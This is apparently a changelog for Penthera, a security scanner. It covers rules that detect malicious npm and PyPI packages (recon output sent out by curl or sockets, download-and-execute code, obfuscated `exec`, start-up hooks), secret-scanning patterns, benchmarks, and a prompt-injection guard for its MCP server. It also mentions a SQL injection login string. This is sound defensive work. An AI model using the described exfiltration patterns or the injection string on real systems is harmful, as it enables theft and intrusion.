  the environment passed to a call (`post(url, { ...process.env })`) as bulk
  environment access.
- **New finding: an entry file that sends command output out.** A file the
  package loads (`main`, `module`, `exports`) that runs a recon command
  (`whoami`, `ls`, `$(...)`) and sends the output with curl, a DNS lookup or a
  socket is reported at medium severity, with no install hook needed.
- **New finding: a dependency installed from a URL.** A `dependencies` or
  `optionalDependencies` entry that is an `http(s)://` tarball on a host
  other than the npm registry, GitHub, GitLab or Bitbucket is reported at
  medium severity. Git specs, aliases and `devDependencies` are left alone.
- **Fewer false alarms on Python `setup.py`.** Build code is now risky only
  when it downloads and runs: a shell next to network code, a download or
  send command, a recon command such as `whoami`, or decoded code. Running
  git, a compiler or a build tool, or `exec` of a local version file, is
  still reported as an install script, at low severity.
- On the E11b dev split, malicious npm packages that carry a payload go from
  0.66 to 0.83 flagged (69 to 87 of 105), with no new false alarm on 150
  popular npm packages or on 2,072 other packages from a local npm cache.
  False alarms on 150 popular PyPI packages drop from 11 to 1, while
  malicious PyPI packages go from 113 to 112 of 149 flagged.
- **New finding: Python code that reaches the network when imported.** A
  module whose module-level code, or a local function that code calls, makes
  a network call or runs a download or send command is reported at medium
  severity. Only modules an import can load count: top-level modules and
  files in a folder with an `__init__.py`. Tests, scripts, examples, docs,
  `setup.py`, `__main__.py` and code under the `__main__` guard do not.
- **New finding: a chat bot token or webhook key next to network code.** A
  Python library file that holds a chat bot token or a webhook URL with its
  key, and has network code, is reported at high severity. The finding does
  not repeat the key.
- **"Runs code it downloads" now covers Python.** A file that downloads to
  disk and, within 15 lines, starts the file or makes it executable, or runs
  a response with `exec`, is reported at high severity.
- **More Python obfuscation forms.** A statement hidden after 150 or more
  spaces, `exec` of an encoded literal through a renamed decoder, and `exec`
  reached through `builtins` now count.
- **`setup.py` helpers are followed further.** Penthera reads the helper
  modules `setup.py` imports three levels deep, prefers a package over a
  module of the same name as Python does, finds code under `src/`, and counts
  `pip install` run from build code as risky.
- On the E11b dev split, malicious PyPI packages go from 112 to 138 of 149
  flagged (0.75 to 0.93), with 1 false alarm on 150 popular PyPI packages
  before and after, none on 150 popular npm packages, and no new finding on
  221 other wheels from a local uv cache.
- **The password rule reads key names by their words.** It finds a password
  under a quoted key (`"password": "…"`, `'db_pass' => '…'`) and under a key
  with a prefix or suffix (`old_password`, `password1`, `adminPassword`,
  `DB_PASSWORD`), with `:`, `=`, `=>` or `:=`. Keys that are about a password
  rather than holding one (`password_hash`, `LABEL_PASSWORD`,
  `allow_empty_password`) are skipped.
- **Fewer false alarms on passwords.** Stored hashes (`$2b$…`, `{SSHA}…`),
  variable references (`$DB_PASS`, `#{password}`), booleans, labels and
  translated words, names (`keystore.password`), published defaults (`admin`,
  `changeit`), keyboard and counting sequences (`123456`, `qwerty`) and test
  values (`test123`) no longer count as a hardcoded password. Files in a
  translation folder (`locales/`, `i18n/`) get the fixed-shape rules only, as
  docs do.
- **Passwords in config files without quotes.** In YAML, `.properties`,
  `.env`, `.ini`, `.conf`, TOML and `.cfg` files a bare value counts too
  (`POSTGRES_PASSWORD: …`, `spring.datasource.password=…`). References
  (`${DB_PASSWORD}`, `{{ … }}`, `ENC(…)`, `env(…)`), YAML tags and aliases,
  paths, URLs and numbers do not.
- **The generic API key rule reads key names by their words too.** It finds
  API keys, API tokens, client secrets, auth tokens and AWS secret access
  keys under quoted, prefixed and suffixed keys (`"apiKey":`,
  `STRIPE_API_KEY`, `client_secret`), and bare values in config files. Names
  and stand-ins (`my_api_key`, `sk_test_…`), plain words, digits only and
  public or publishable keys no longer count.
- **More private-key shapes.** DSA keys, encrypted PKCS#8 keys
  (`ENCRYPTED PRIVATE KEY`) and PGP private key blocks are found, and so are
  keys built by string concatenation (`"-----BEGIN …\n" +`) or written on one
  line inside a JSON string. A key still needs its base64 body.
- **A file with many secrets lists them all, up to 200.** The scan stopped
  looking after 50 hits of one rule in a file, while a finding lists up to 200
  lines. It now looks for as many as it can list.
- **More provider token formats.** AWS temporary access keys (`ASIA…`, from
  STS) are found next to long-term ones (`AKIA…`), and so are every GitHub
  token prefix (`gho_`, `ghu_`, `ghs_`, `ghr_` and fine-grained
  `github_pat_`, not only `ghp_`), Stripe restricted live keys (`rk_live_`)
  and Postman API keys (`PMAK-`). AWS's documented example keys (they spell
  `EXAMPLE`) and runs of `X` don't count.
- **Tokens and secrets under more names.** The generic API key rule also
  finds OAuth access, refresh and ID tokens, bearer and session tokens,
  OAuth 1 token secrets, consumer, app, signing, webhook and cookie secrets,
  and a key named just `token` or `secret`. Because these names also hold
  test data and words, the value has to look generated: 16 characters or
  more, mixed character classes, not words, an email, a reference, an elided
  example or a typed run like `123456`. Pagination cursors (`next_token`) and
  names (`secret_name`) don't count.
- **reStructuredText, AsciiDoc and `.markdown` files are read as docs.** As in
  `.md` and `.txt`, only the rules that match a fixed shape (provider keys,
  private keys) run on them.
- **The secret scan reads more files.** It now reads key files (`.pem`, `.key`,
  `.p8`, `.ppk`), PHP, C#, `.properties`, `.conf`, `.xml` and Terraform state,
  plus any file without an extension that starts with a private-key header. In
  `.txt` and `.md` it runs only the rules that match a fixed shape (provider key
  prefixes and private keys), because docs are full of example passwords.
- **Fewer false alarms on secrets.** A private key must have its base64 body,
  so docs that only name the header, or elide the key as `...`, no longer count.
  A value that is just the key's name (`password = "password"`) and AWS's
  documented example access key are treated as placeholders.

### Changed

- **CI:** the install matrix's upgrade test now starts from 1.9.0, the
  version on npm `latest`.
- **Package size budget raised to 900 KB packed / 2.4 MB unpacked** for the
  E11b round-2 detection work (library mode's helper hop, more secret token
  formats, the PyPI malware passes). Still one runtime dependency.
- **A root `.mcp.json`** offers Penthera's own MCP server, pinned to 1.9.0, to
  agents that open this repository, and lets directories such as
  cursor.directory detect it. The internal audit keeps the pin in sync.
- **A secret finding lists every line it hit.** The scan still reports one
  finding per rule and file, so baselines and suppressions keep their ids, but
  the finding now carries `lines`, its description names the other lines, the
  terminal shows `+N more`, and SARIF lists them as related locations. A file
  with ten keys now shows ten places to fix.

### Fixed

- **No false litellm alarm.** Host indicators from the rule packs now match
  whole hostnames only, and every occurrence is checked. The attacker domain
  `litellm.cloud` no longer fires on `litellm.cloudflare_api_key` in the
  benign litellm 1.106.3, which E11 found. Subdomains, URLs and a host at the
  end of a sentence still match.
- **`--json` to a pipe no longer cuts the report off.** The CLI exited right
  after writing, so on a pipe (`penthera --json | jq`) any report over 64 KiB
  arrived truncated and was not valid JSON. It now exits once stdout has drained.

### Site

- **HSTS preload** on penthera.org, so browsers can ship it as HTTPS-only.

### Docs

- **E11: Penthera on public benchmarks.** A pre-registered study
  (`docs/research/prereg/E11-public-benchmarks.md`) and a runner
  (`npm run bench:public`, in `bench/public/`) score Penthera on datasets other
  people labelled: Samsung CredData for the secret scan, SecBench.js for
  code-execution sinks, and DataDog's malicious npm and PyPI packages, against
  a popular-package baseline, for the dependency scan. Results, with Wilson
  intervals, limits and rule ideas, are in `bench/public/RESULTS.md`. On
  CredData, secret precision is 0.58 [0.55, 0.60] and in-scope recall 0.27
  [0.26, 0.29], mostly because `.txt` and `.md` files are not read. On
  SecBench.js, no library command injection was found (0 of 96). The
  dependency scan flags 0.80 [0.75, 0.84] of malicious PyPI and 0.44 [0.39,
  0.50] of malicious npm packages, and 0.08 [0.06, 0.12] of popular PyPI and
  0 of 300 popular npm packages. Malware
  samples are only read as text, under `/private/tmp`, and deleted after the
  run. No rule changed.
- **E11b: a sealed dev/test split for improving on E11.** A draft amendment
  (`docs/research/prereg/E11b-improvement-study.md`) fixes the split, its
  SHA-256 hashes, the scoring units, the guards and the targets before any
  rule is tuned. `npm run bench:public -- --split dev` scores only the dev
  half; the test half runs once, at the end. The dev baseline and reference
  runs of gitleaks, detect-secrets and GuardDog are in
  `bench/public/RESULTS.md`.
- **E11b: eight more secret scanners on CredData dev.** TruffleHog,
  Nosey Parker, Kingfisher, ripsecrets, secretlint, Whispers, deepsecrets
  and CredSweeper run pinned, offline and scored the same way as gitleaks and
  detect-secrets. The table and its limits are in `bench/public/RESULTS.md`.
  CredSweeper was trained on CredData, so its row is not comparable.
- **E11b: seven more free tools on the DataDog malware set (dev).** ClamAV,
  YARA with YARA-Forge core, OSSGadget detect-backdoor, malcontent,
  Bandit4Mal and Aura run pinned, offline and static only, next to GuardDog,
  each flagging at its own default level
  (`bench/public/competitors-malware-tools.mjs`). OSV-Scanner with an offline
  OpenSSF malicious-packages snapshot is shown but not ranked: it looks up
  packages already reported, it does not detect. Packj was skipped: it needs
  the registry at scan time.
- **Ready for the Docker and Cline MCP catalogs.** `llms-install.md` gives
  Cline the `cline_mcp_settings.json` block, the Node.js 22 requirement and
  what the tools may do. `docs/commands/mcp.md` shows how to run the server in
  a container, where client roots are host paths: the server drops roots it
  cannot find and falls back to `--root`, now covered by a test. The Docker
  image's description is the approved one-liner, and `site/tools/logo.mjs`
  renders the 400 × 400 logo at `assets/penthera-logo-400.png`.
- **Public benchmark results, near the top of the README and on penthera.org.**
  On a sealed half of four public datasets, against up to ten free tools each:
  #1 on npm and PyPI malware, tied #1 on JavaScript library injection bugs,
  #2 on leaked secrets. Every table, interval and caveat is in
  `bench/public/RESULTS.md`; the README and the site are generated from the
  same numbers file. The walkthrough video moved below the star history.
- **README: dropped "One real fix".** The penthera.org before/after was a
  marketing example, not evidence. The README now leads with what it is and
  how to start.
- **README:** a status per part (stable, beta, experimental) and "Verify it
  yourself" with `npm audit signatures` and `penthera rules list`.

## [1.9.0] - 2026-10-23

Everything in [1.9.0-rc.1](#190-rc1---2026-10-22) below, plus:

### Security

- **Active modes ask before they start, and are rate-limited.** `--deep`,
  `--fuzz`, `--adaptive`, `--all` and `--profile deep` now need a
  confirmation bound to the target, as METHODOLOGY.md already promised;
  before, `--deep` only printed a warning. In a terminal Penthera asks (a yes
  for a target on this machine, the hostname typed back for any other).
  Without a terminal, pass `--confirm-target <host>`; a missing or mismatched
  host stops the run with exit code 2 before any request. This also covers
  the login burst and SQL error check that now run only under `--deep`. The
  wizard's deep and custom scans go through the same gate. Scripts that run
  active modes in CI need the new flag.
- New `--rate <n>`: one requests-per-second cap per scan, shared by all
  concurrent probes. Active scans default to 10; other scans have no limit
  unless set; `--rate 0` removes it. Waiting for a slot does not count toward
  a request's timeout or its measured duration, so timing-based checks are
  unaffected. The report records the cap as `egress.rateLimit`.

### Changed

- **`penthera ui` looks and reads like penthera.org.** The verdict is the
  headline, the score is a 10 × 10 grid of pixels, and each screen has one
  blue button. A run opens in check and fix mode, with Back at the top left
  (or `Esc`). The report and the plain-words box are brushed-metal plates lit
  by the pointer; the light is off with reduced motion and on touch screens.
  The inspector now says how to check a fix, and Simple mode folds what was
  fixed into one line. Nothing the dashboard reads, runs or sends changed.
- **Fresh screenshots and recordings.** The dashboard screenshots, the
  80-second walkthrough, the README loop, the terminal clips, the site's hero
  loop and the link-preview reel show the current dashboard and CLI. The reel
  now ends on the live-check share card.

### Fixed

- **A file that disappears mid-scan no longer stops the repo scan.** A SQLite
  `-wal` file deleted while `--repo` walked the tree crashed it with `ENOENT`.
  The walker now checks names before it stats an entry and skips any entry
  that is gone, or is no longer a regular file, by the time it is read.
- **Virtualenvs, Python tool caches and note vaults are skipped.** `venv`,
  `.venv`, `site-packages`, `__pycache__`, `.tox`, `.nox`, the mypy, pytest
  and ruff caches, `.obsidian`, and any folder with a `pyvenv.cfg` are no
  longer scanned for secrets. On the Python repository that found this, 42 of
  45 critical and high findings were third-party code in a venv.
- **The secret scan follows `.gitignore`.** In a git work tree, ignored folders
  are skipped like `node_modules`. A key in a single ignored file (the usual
  local `.env`) is still reported, at low with `localOnly: true`, since it is
  never committed.
- **Large files are scanned instead of skipped.** Files are read in 8 MB
  chunks that overlap, up to 512 MB per file (was a 16 MB skip), with the
  same line numbers as before. Runs of 512 or more base64 characters (inlined
  images, fonts) are blanked before matching, so `AIza...` or `AKIA...` shapes
  inside image data are no longer reported.
- **The coverage ledger matches what the secret scan read.** Files in a
  folder the scan skips (a virtualenv, a tool cache, a folder git ignores)
  are listed as "in a folder the secret scan skips", not as read.
- **The `.env.local` template matches again.** Its regex used an inline
  `(?m)` flag, which JavaScript rejects, and an unbounded repeat the regex
  guard refuses, so a served `.env.local` was never reported. The multiline
  flag now goes in the matcher's `flags`, and a test checks that every
  built-in template regex compiles and passes the guard.
- **A single-page app no longer reads as a leaked file.** The URL scan's
  sensitive-file check reported `/.env.production`, `/actuator/env` and
  others as "contains sensitive data" when an app served its index.html for
  every path and that page named `API_KEY` or similar. HTML pages no longer
  count for that check; `/phpinfo.php` and `/server-status` are recognised by
  their own page text instead.
- **No more critical "command-injection" for a Map lookup and a regex.** In a
  repo scan, `results.get("/robots.txt")` counted as a route and
  `/re/.exec(s)` as a shell exec. A route now needs a handler after its path,
  and `.exec(` counts only on `child_process`, `cp` or `shell`, or as a bare
  `exec(`. A route that passes request input to `child_process` still fires.
- **penthera.org:** the check-and-fix report starts below the header at every
  window size, instead of overlapping the logotype on wide screens.
- **penthera.org:** the share image and the link-preview reel carry a content
  hash in their URL, so X, LinkedIn and others pick up a changed card at once
  instead of showing a cached one.

### Site

- **Two landing pages, one search question each.** `/website-security-check`
  lists every check the live check runs and every request it sends;
  `/lovable-bolt-app-security` says what it finds in an app built with
  Lovable, Bolt or Base44, and what it cannot see, such as Supabase row level
  security. Both lead to the live check, are in the sitemap and `llms.txt`, and
  are linked from the footer. They are Markdown files in `site/pages/`.
- **IndexNow.** The key file is served at the site root, and
  `node scripts/indexnow.mjs` submits the sitemap's URLs after a deploy. It is
  run by hand, never by the build.
- **A 9:16 share card** for TikTok, Reels and Stories:
  `site/media/social/story.png` (1080 × 1920).
- **More npm keywords** for search on npmjs.com: `mcp-server`,
  `model-context-protocol`, `agent-skill`, `security-scanner`, `vibe-coding`,
  `secrets`, `website-security`, `security-headers`.
- **Current limitations, with what is planned for each.** The limits have a
  grey band of their own on penthera.org, with a roadmap line per limit,
  planned integrations (AI app builders such as Base44, Lovable and Bolt;
  preview deployments) marked as planned, and links to the methodology, the
  FAQ and the roadmap. The comparison now shows where each tool goes further
  and folds the full table behind a toggle. The hero labels are blue
  highlighter marks, and the problem line above them is marked line by line.
- **Only production builds on Vercel.** Pull request previews are skipped to
  save build hours; `node site/serve.mjs` serves the same site, headers and
  live check locally.
- **penthera.org tells one story, and agents can read all of it.** The page
  now runs problem, answer, what it checks, how to trust it, a numbered tour,
  the comparison, three ways to start (CLI, Agent Skill, MCP server, each
  with a copy button), "Before you install" and a "For agents" section.
  Sections that repeated each other are merged: the EU rules and Open R&D are
  FAQ answers, the walkthrough opens the tour. The build now also writes
  `llms-full.txt` (README.md and the user docs as one file), each docs page
  as Markdown under `/docs/`, `sitemap.xml`, `robots.txt` and
  `/.well-known/security.txt`, all from the repo. On a 375 px phone the
  comparison table no longer widens the page to 731 px.
- **A live security check on penthera.org.** Type an address, confirm it
  is your site and slide to scan. You get a score, the failures first with
  evidence, a fix and a command to verify it, and a prompt for your coding
  agent built from the checks you pick. The check is passive, only what one
  browser visit loads: headers, TLS, cookies, secrets and vulnerable
  libraries in the page and its scripts, SRI, mixed content, SPF, DMARC, CAA
  and security.txt. Nothing is stored, site owners can opt out in
  robots.txt, and the terms are at `/terms`. Deeper testing stays on your own
  machine: `npx penthera <url>`. The API is described in `/openapi.json`.
- **A clearer page.** Eight chapters, each answering one question once, and
  an About chapter. The drag-and-drop file check is gone. Brushed-metal
  plates lit by one light that follows the pointer, gradient numbers, a lit
  blue band and soft gradient buttons.
- **Ready for agents.** A Markdown version of the homepage at `/index.md`,
  Markdown 404s for agents that ask for it, JSON-LD, and a When to use
  section in llms.txt.
- **Every version pin on penthera.org comes from `package.json`.** The MCP
  configs and `llms.txt` pinned `penthera@1.9.0`, which is not on npm, so an
  agent that followed them failed. The build now fills in the package version
  (1.9.0-rc.1 today) everywhere, notes that the MCP server is on npm's `next`
  tag while the version is a release candidate, and a test fails if a pin is
  written into the page by hand.

### Docs

- **Docs reorganized around five journeys.** [docs/index.md](../docs/index.md)
  now starts from who you are: I'm new, I use AI coding tools, I run it in CI,
  I need evidence for an auditor, I'm a researcher. The five `docs/use-cases/`
  pages are folded into the command pages that answer the same question, and
  `docs/archive/` is removed (git history keeps it).
- **A shorter README.** What it is, a 30-second start (CLI, skill, MCP), what
  it checks, and how far to trust it, with the benchmark and E10 caveats next
  to the numbers.
- **`AGENTS.md`** for coding agents working on or with Penthera: commands,
  layout, the rules CI enforces, and pinned versions.
- **Correct version pins.** MCP examples pin `penthera@1.9.0-rc.1` (npm `next`)
  until 1.9.0 ships; CI examples pin 1.8.1 instead of 1.7.0. CONTRIBUTING,
  ROADMAP and SECURITY describe the 1.9 release candidate.
- **Try a release candidate with `npx penthera@next`**, not an install: an
  installed rc stays pinned in the lockfile. The Claude skill says so too.

## [1.9.0-rc.1] - 2026-10-22

Release candidate for 1.9.0, on npm's `next` dist-tag (`npm install penthera@next`).
New: `penthera mcp` (an MCP server for coding agents, local and read-only by
default), opt-in AI mode where a local model proposes and Penthera's rules
verify, new detection rules, and default scans that send no attack payloads.

### Added

- **Coverage ledger** in every `--repo` report (terminal, Markdown, JSON
  `coverage`): which files each check read, which it did not and why, and the
  source files no code analysis looked at. It reads only file names and sizes,
  and is the first step toward an opt-in AI mode.
- **AI mode, opt-in and experimental: `penthera --repo . --ai`.** A model in
  your local Ollama reads your code part by part and proposes problems no rule
  describes; Penthera checks each proposal with its rules. Confirmed ones mark
  the rule finding "also proposed by AI"; the rest are shown as
  "model-proposed, unverified", apart from rule findings, and never change the
  exit code. Every run asks first (default no), on stderr; runs that cannot ask
  need `--ai-consent local` or `"ai": { "allow": ["local"] }` in
  `penthera.policy.json`, or stop with exit 2 before scanning. Ollama cloud
  models (`-cloud`) are recognised and need a second screen where you type
  `ollama.com`. Secrets are masked before any code reaches the model; budgets
  (`--ai-budget`) are hard stops; consents are logged locally
  (`penthera ai consent`). `penthera ai models` lists models and where they
  run. See [docs/ai-mode.md](docs/ai-mode.md).
- **AI mode in the dashboard.** New scan has an AI mode switch, off; turning
  it on opens the consent sheet on every scan (a picture of where the code
  goes, the model picker, the terminal's exact consent lines, two equal
  buttons; cloud models need `ollama.com` typed). The server checks the
  model's route with Ollama itself and logs the consent. Runs show an
  "AI · local" tag, unverified proposals are folded under their own heading,
  and Settings lists the consent log.
- **`penthera verify <findings.json>`** checks findings from an AI security
  audit against Penthera's rules on your checkout. It reads Cloudflare's
  security-audit skill `findings.json` (schema vendored from commit `c1c8a8c`,
  MIT). A finding a rule agrees with is shown as Penthera's own finding, marked
  "also proposed by" the model; the rest are labelled "model-proposed,
  unverified" and never fail CI. Penthera runs no model and sends nothing
  anywhere. See [docs/commands/verify.md](docs/commands/verify.md).
- **`--audit-seeds <file>`** writes repo findings in the security-audit
  skill's `findings.json` schema, as seeds for an AI audit: each entry is
  `needs_validation`, names its class and the line the rule matched, and is
  checked against the skill's schema before it is written.
- Risky-pattern findings from `--repo` now carry the repo-relative `file` and
  the `pattern` name.
- **`penthera mcp`: Penthera as an MCP server for your coding agent.** Claude
  Code, Cursor, Codex, VS Code and Windsurf can call it over stdio. Add it
  with a pinned version: `claude mcp add penthera -- npx -y penthera@1.9.0 mcp`.
  Six read-only tools: `scan_repo`, `scan_url` (passive only),
  `check_dependencies`, `audit_ai_tooling`, `explain_finding` and
  `runtime_advisories`. Results are structured JSON plus a summary, with
  evidence at `file:line`, confidence labels and each tool's limits.
  - Tools read only inside the workspace roots, and symlinks cannot lead
    out. `scan_url` reaches loopback, or hosts you list with
    `--allow-host`; active modes are not reachable over MCP.
  - Text from scanned files has invisible characters removed and is marked
    as data, so a file cannot steer the agent through the results.
  - Speaks MCP 2026-07-28 and the earlier `initialize` versions. No new
    dependency, no port, no telemetry.
  - `server.json` and `mcpName` for the MCP Registry
    (`io.github.danoszz/penthera`). See `docs/commands/mcp.md`.
- **Secret findings carry the line number**, so reports and SARIF point at
  the line.

### Detection

- Three exposure checks in the default URL scan, each a documented miss in
  the E10 pilot (Juice Shop). All send plain `GET`s, no payloads:
  - a public Prometheus `/metrics` endpoint (medium), matched on the
    exposition format, so an SPA's index page at `/metrics` does not count;
  - browsable directory listings (medium) in folders that `robots.txt`
    disallows and in common upload and backup folders, matched on the
    listing's page title;
  - a stack trace in the error page for a path that does not exist (low),
    matched on Node.js, Python, Java, PHP and .NET frame shapes.
- The header audit reports an `X-Powered-By` header (low, `confirmed`), such
  as Express's default `X-Powered-By: Express`. It was a documented miss in
  the E10 pilot (DVNA). The finding names the value and how to turn the
  header off.
- The secret scan reads Terraform and HCL files (`.tf`, `.tfvars`, `.hcl`).
  A private key inline in a Terraform file was a documented miss in the E10
  pilot (Juice Shop).
- New secret rule: a session signing secret written into
  `session({ secret: '...' })` or `cookieSession(...)`, including a hardcoded
  fallback after `process.env.X ||` (high). Express's documented example,
  `'keyboard cat'`, was a documented miss in the E10 pilot (DVNA).
- The repo scan looks for code-execution sinks in all server code, not just
  route handlers: `eval`/`new Function` with a non-constant argument, `vm`
  calls and `child_process` `exec` with request data in their arguments.
  A taint-lite pass (assignments and destructuring within one file) sets the
  confidence: `likely` when request data reaches the sink, `potential` for an
  `eval` of a value it cannot trace. Before, a repo with an Express `routes/`
  folder stopped before any code-pattern check; three E10 pilot misses (DVNA's
  `exec` in `core/appHandler.js`, Juice Shop's B2B `vm` and profile `eval`)
  came from this.
- The advisories pack knows MongoDB: end-of-life lines from MongoDB's
  lifecycle schedule (4.4 ended 2024-02-29, 5.0 on 2024-10-31, 6.0 on
  2025-07-31, and the interim releases), matched against the official `mongo`
  image in Dockerfiles and compose files and `mongodb` in `.tool-versions`.
  `mongo:4.4.29` in Juice Shop's compose file was a documented miss in the
  E10 pilot. **The pack is unsigned in this change**: the maintainer signs it
  (`scripts/rules/sign-pack.sh`) before release.

### Changed

- **Faster merges for contributors.** Pull requests get a quicker install check
  (Linux and macOS, Node 22), and docs-, site- or benchmark-only changes skip it.
  The merge queue and `main` still run the full matrix (Linux, macOS and
  Windows on Node 22 and 24, plus the upgrade test). Release notes are written
  as fragments in `changelog.d/`, so parallel pull requests no longer conflict
  on `CHANGELOG.md`.
- **The default scan sends no attack payloads to your login.** A URL scan
  used to POST nine logins and an `' OR '1'='1` string to `/api/login`,
  which a CDN firewall (Vercel, Cloudflare) can read as an attack and start
  challenging you. Now `quick` sends no login request, `standard` sends one
  login with invalid credentials (to catch a login that accepts anything),
  and the rate-limit burst and the SQL error check run only with `--deep`.
  The MCP `scan_url` tool follows the same profiles.

### Fixed

- `penthera ui` listens for SIGINT and SIGTERM before it prints that it is
  listening. A signal that arrived in between got the default action and
  killed the process without "Stopped." (seen as a hung CI test; about one
  run in a hundred locally). The test now fails within seconds with the
  child's output instead of hanging for three minutes.
- `--repo` scans of Express, Hono and Fastify apps with a `routes/`, `api/` or
  `server/routes/` folder now get route discovery, trust-boundary and
  risky-pattern checks. That folder was taken for a Next.js API root, no
  `route.js` files were found there, and route analysis stopped. An explicit
  `--api-root` is still used as given.
- **TLS keys anyone can compute.** URL scans report, as critical, any
  certificate in the served chain whose EC public key (P-256, P-384, P-521) is
  k·G for a private scalar k below 1024. The private key then follows from
  the certificate alone. This is the flaw in eMudhra's P-384 intermediates
  ([Mozilla bug 2083449](https://bugzilla.mozilla.org/show_bug.cgi?id=2083449),
  private keys below 256). The check is arithmetic, not a list, so it has no
  false positives and no data to maintain. Research note:
  [docs/research/emudhra-weak-keys-2026-10.md](docs/research/emudhra-weak-keys-2026-10.md).
- **Node.js security release of 21 October 2026** in the `advisories` pack:
  CVE-2026-111497 (Brotli decoder out-of-bounds write, remote code execution)
  and the TLS certificate hostname bypasses CVE-2026-106069, CVE-2026-105483
  and CVE-2026-106072, fixed in 22.23.4, 24.22.1 and 26.12.1, from
  [nodejs.org](https://nodejs.org/en/blog/vulnerability/october-2026-security-releases).
  Node.js has no server banner, so repo scans find it (`.nvmrc`,
  `.node-version`, `.tool-versions`, `node:` images); 20.x and 25.x are
  reported as end-of-life lines. The pack's signature was removed with the
  change; `npm run rules:check` fails until the maintainer re-signs it.
- **Python start-up code in wheels.** `penthera deps` now finds `.pth` files
  and a shipped `sitecustomize.py` / `usercustomize.py` wherever a wheel puts
  them at the site-packages root, including `<name>-<version>.data/purelib/`
  and `platlib/`, the layout the malicious litellm 1.107.0 used
  ([OSV MAL-2026-2144](https://osv.dev/vulnerability/MAL-2026-2144)). Before,
  only top-level `.pth` files were read, so that wheel's hook was missed until
  it was installed. A `.pth` import of clean code is now medium (was low);
  risky code behind it, or any shipped `sitecustomize.py`, is high. The
  `penthera install` policy holds `startup-hook` for approval by default.
- **PyPI indicators.** A new rule kind, `ioc-pypi-package` (PEP 503 names,
  PEP 440 versions, kept apart from npm names), and a new bundled pack,
  `ioc-pypi-2026`, with the litellm 1.82.7, 1.82.8 and 1.107.0 versions, the
  1.107.0 payload files by SHA-256 and its endpoints. Python scans now run
  `ioc-file` and `ioc-host` rules too. The pack is unsigned until the
  maintainer signs it, so `npm run rules:check` fails until then.
- **The pre-commit hook keeps working when the npx cache is cleaned.** A hook
  installed through `npx penthera` pointed at a copy in npm's cache; once
  that was gone, every commit skipped the check silently. It now falls back
  to the same version through npx (`npx -y penthera@<version> hook run`,
  pinned), and only skips, with a clear warning, when that cannot run either.

### Site

- The FAQ says how to scan your own site behind Vercel's or Cloudflare's
  firewall: allow your IP first, or scan a preview URL.

### Docs

- README, ROADMAP and the research plan describe what is on main for 1.9
  (`penthera mcp`, AI mode, new detection, no attack payloads by default) and
  list the E10 benchmark.

## [1.8.1] - 2026-10-22

A fixes-only release. Runtime advisories are more careful: pre-release builds
are never reported as having the fix, a banner without a distribution token is
at most `potential`, release lines older than a flaw are not reported as
affected, and two more banner formats are read. `penthera ui` now stops
cleanly under `npx`.

### Fixed

- Runtime advisories no longer claim `likely` for a banner that may be a
  patched distribution package. Debian 11 to 13, Ubuntu 24.04 and later, and
  RHEL print plain upstream PHP versions, so a patched Ubuntu 24.04
  `X-Powered-By: PHP/8.3.6` behind nginx or a CDN was reported as critical
  and likely affected. For PHP, Apache httpd, nginx, Python and OpenSSL,
  "affected" and "end of life" findings from a banner with no distribution
  token are now `potential`, with a "check on server" note and the check
  command. Severity is unchanged. Official images and version files are
  upstream builds and stay `likely`. Found by the runtime-strings test set
  (L1 in [#97](https://github.com/danoszz/penthera/pull/97)).

- Runtime advisories resolve Node.js LTS codenames to their release line:
  nvm's `lts/iron` in `.nvmrc` and the node image's `iron`, `jod-alpine`
  and `hydrogen` tags. They read as no version before, so `lts/iron` (Node.js
  20, end of life 30 April 2026) went unreported. Found by the
  runtime-strings test set (B4 in
  [#97](https://github.com/danoszz/penthera/pull/97)).
- Runtime advisories read aiohttp's `Server: Python/3.9 aiohttp/3.8.6`.
  aiohttp prints only the Python release line, and the banner pattern needed
  x.y.z, so an end-of-life Python behind aiohttp went unreported. Found by
  the runtime-strings test set (B3 in
  [#97](https://github.com/danoszz/penthera/pull/97)).
- Runtime advisories honour `introduced` on older release lines. CVE-2021-41773
  and CVE-2021-42013 exist only in httpd 2.4.49 and 2.4.50. Yet
  `Apache/2.2.34` and `httpd:2.2` were reported critical, "end of life, no
  fix", and CentOS 6's `Apache/2.2.15 (CentOS)` was "check on server". A line
  older than the one the flaw was introduced on now gets no verdict for it.
  The end-of-life finding stays. Found by the runtime-strings test set (B1 in
  [#97](https://github.com/danoszz/penthera/pull/97)).
- Runtime advisories read pre-releases correctly. `PHP/8.4.27-dev`, a PHP-8.4
  branch build from before 8.4.27, was taken for a distribution build of
  8.4.27 and reported as having the 21 October fix. Now `-dev`, alpha, beta
  and RC builds (`8.5.0RC1`, `3.15.0rc1`, `4.1.0-beta2`, `php:8.6.0RC4-fpm`)
  sort below their release, so a pre-release of the fixed version is
  affected. A pre-release of the version after the fix (`8.4.28-dev`) is
  "check on server", never "has the fix". Found by the runtime-strings test set
  (B2 in [#97](https://github.com/danoszz/penthera/pull/97)).
- **`npx penthera ui` stops cleanly on Ctrl-C and SIGTERM.** npm forwards
  the signal to penthera right after the terminal delivered it, and the
  second copy could kill the dashboard before it printed "Stopped." and
  closed its server. Repeated signals are now ignored while it stops. This
  was the intermittent macOS failure in the install-matrix smoke check.

### Site

- penthera.org counts anonymous page views and load times with Vercel Web
  Analytics and Speed Insights (cookieless, served from the same origin). The
  CSP now allows connections only to those two paths on penthera.org; the
  browser check still sends nothing, and the page says so. The CLI, the
  dashboard and the npm package have no telemetry, unchanged.
- A shared penthera.org link now plays a 14-second muted reel in iMessage
  and other apps that support `og:video`: setup, an offline scan, the
  verdict, the PHP advisory of 21 October 2026, and the share card.
  `og.png` stays the poster and the fallback; X keeps the image card.
  Rendered by `site/tools/reel.mjs`.

### Research

- Draft protocol for experiment E10: Penthera against six deliberately
  vulnerable apps with public answer keys (Juice Shop, DVNA, NodeGoat, DVWA,
  crAPI, WebGoat), each pinned by commit and image digest. Answer keys in
  `bench/known-vuln/`, frozen before any scan; an opt-in runner
  (`npm run bench:known`, not in `npm test` or the package) starts the apps
  isolated in Docker on 127.0.0.1. A pilot on Juice Shop and DVNA is in
  `bench/known-vuln/RESULTS.md`, marked as a pilot.
- Each of the pilot's 13 standard-run misses is verified in
  `bench/known-vuln/MISSES.md` (all real gaps; none a scoring artefact).
  A re-run after the fixes that followed (#107, #108, #110, #111) is in
  `bench/known-vuln/RESULTS-after-fixes.md`, next to the unchanged pilot:
  pooled standard recall 1/14 to 10/14 at the same precision, flagged as not
  independent, with WebGoat as a held-out app that did not change. The
  runner gains `--out <file>`.

### Docs

- Compared with Cloudflare's security-audit skill: a side-by-side in
  `docs/compare/` and a research note on how Penthera can read its findings,
  re-check them with rules and seed it, plus a proposed experiment (E9).
